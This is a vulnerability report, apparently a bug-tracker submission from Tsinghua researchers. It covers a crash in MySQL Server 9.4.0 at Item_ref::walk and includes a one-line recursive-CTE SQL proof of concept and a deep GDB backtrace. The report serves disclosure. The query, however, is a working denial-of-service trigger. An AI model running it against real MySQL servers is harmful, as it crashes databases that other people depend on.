Hi, I found a potential security bug recently in the latest release version of MySQL server which crashes the server. The detail is as follow.

Description:

MySQL server 9.4.0 crashes at Item_ref::walk

Server Version:
MySQL Server 9.4.0 (docker)
docker.io/library/mysql:9.4.0
sha256:90a3b642725710b3a8093cd1bdd678f7c618aa38ea33afd4d5e5fca21c0b88b0

Reported by:
Jingzhou Fu in WingTecher Lab of Tsinghua University
Zhiyong Wu in WingTecher Lab of Tsinghua University
Jie Liang in WingTecher Lab of Tsinghua University and Beihang University (email: liangjie.mailbox.cn@gmail.com)
Qifan Liu in WingTecher Lab of Tsinghua University and Beihang University (email: imchifan@buaa.edu.cn)

OS version and name:
Ubuntu 20.04.2 LTS (Focal Fossa)
Linux 5.4.195-1-pve #1 SMP PVE 5.4.195-1 (Wed, 13 Jul 2022 13:19:46 +0200) x86_64 x86_64 x86_64 GNU/Linux

PoC:
SELECT (WITH RECURSIVE x AS (SELECT 'x' UNION SELECT x FROM x WHERE (WITH x AS (SELECT x) SELECT AVG(10) OVER () IN (SELECT AVG('0') ^ x) FROM x)) SELECT x FROM x);

GDB Trace:
```
#0  0x0000000000ac13cf in Item_ref::walk(bool (Item::*)(unsigned char*), enum_walk, unsigned char*) ()
#1  0x0000000000e9137a in Item_func::walk(bool (Item::*)(unsigned char*), enum_walk, unsigned char*) ()
#2  0x0000000000ac13d5 in Item_ref::walk(bool (Item::*)(unsigned char*), enum_walk, unsigned char*) ()
#3  0x0000000000e9137a in Item_func::walk(bool (Item::*)(unsigned char*), enum_walk, unsigned char*) ()
#4  0x0000000000ac13d5 in Item_ref::walk(bool (Item::*)(unsigned char*), enum_walk, unsigned char*) ()
...
#11748 0x0000000000ac13d5 in Item_ref::walk(bool (Item::*)(unsigned char*), enum_walk, unsigned char*) ()
#11749 0x0000000000e9137a in Item_func::walk(bool (Item::*)(unsigned char*), enum_walk, unsigned char*) ()
#11750 0x0000000000ac13d5 in Item_ref::walk(bool (Item::*)(unsigned char*), enum_walk, unsigned char*) ()
#11751 0x0000000000e9137a in Item_func::walk(bool (Item::*)(unsigned char*), enum_walk, unsigned char*) ()
#11752 0x0000000000b6c960 in Query_block::walk(bool (Item::*)(unsigned char*), enum_walk, unsigned char*) ()
#11753 0x0000000000c64479 in Query_expression::walk(bool (Item::*)(unsigned char*), enum_walk, unsigned char*) ()
#11754 0x0000000000f1098c in Item_subselect::walk(bool (Item::*)(unsigned char*), enum_walk, unsigned char*) ()
#11755 0x0000000000e9137a in Item_func::walk(bool (Item::*)(unsigned char*), enum_walk, unsigned char*) ()
#11756 0x0000000000b6c960 in Query_block::walk(bool (Item::*)(unsigned char*), enum_walk, unsigned char*) ()
#11757 0x0000000000c64479 in Query_expression::walk(bool (Item::*)(unsigned char*), enum_walk, unsigned char*) ()
#11758 0x0000000000f1098c in Item_subselect::walk(bool (Item::*)(unsigned char*), enum_walk, unsigned char*) ()
#11759 0x0000000000e9137a in Item_func::walk(bool (Item::*)(unsigned char*), enum_walk, unsigned char*) ()
#11760 0x0000000000f78b0d in CreateIteratorFromAccessPath(THD*, MEM_ROOT*, AccessPath*, JOIN*, bool) ()
#11761 0x0000000000c62aa6 in Query_expression::create_iterators(THD*) ()
#11762 0x0000000000f10db3 in Item_subselect::exec(THD*) ()
#11763 0x0000000000ef69a8 in Item_singlerow_subselect::val_str(String*) ()
#11764 0x0000000000e38cad in Item::send(Protocol*, String*) ()
#11765 0x0000000000af9772 in THD::send_result_set_row(mem_root_deque<Item*> const&) ()
#11766 0x0000000001026b53 in Query_result_send::send_data(THD*, mem_root_deque<Item*> const&) ()
#11767 0x0000000000c63fe3 in Query_expression::ExecuteIteratorQuery(THD*) ()
#11768 0x0000000000c643aa in Query_expression::execute(THD*) ()
#11769 0x0000000000bf5f53 in Sql_cmd_dml::execute_inner(THD*) ()
#11770 0x0000000000bf475f in Sql_cmd_dml::execute(THD*) ()
#11771 0x0000000000baf70a in mysql_execute_command(THD*, bool) ()
#11772 0x0000000000bb32ef in dispatch_sql_command(THD*, Parser_state*, bool) ()
#11773 0x0000000000bb541a in dispatch_command(THD*, COM_DATA const*, enum_server_command) ()
#11774 0x0000000000bb61c9 in do_command(THD*) ()
#11775 0x0000000000ced6ef in handle_connection ()
#11776 0x0000000001df4532 in pfs_spawn_thread ()
#11777 0x0000737f4842d1aa in start_thread () from target:/lib64/libc.so.6
#11778 0x0000737f484b15b4 in clone () from target:/lib64/libc.so.6
```
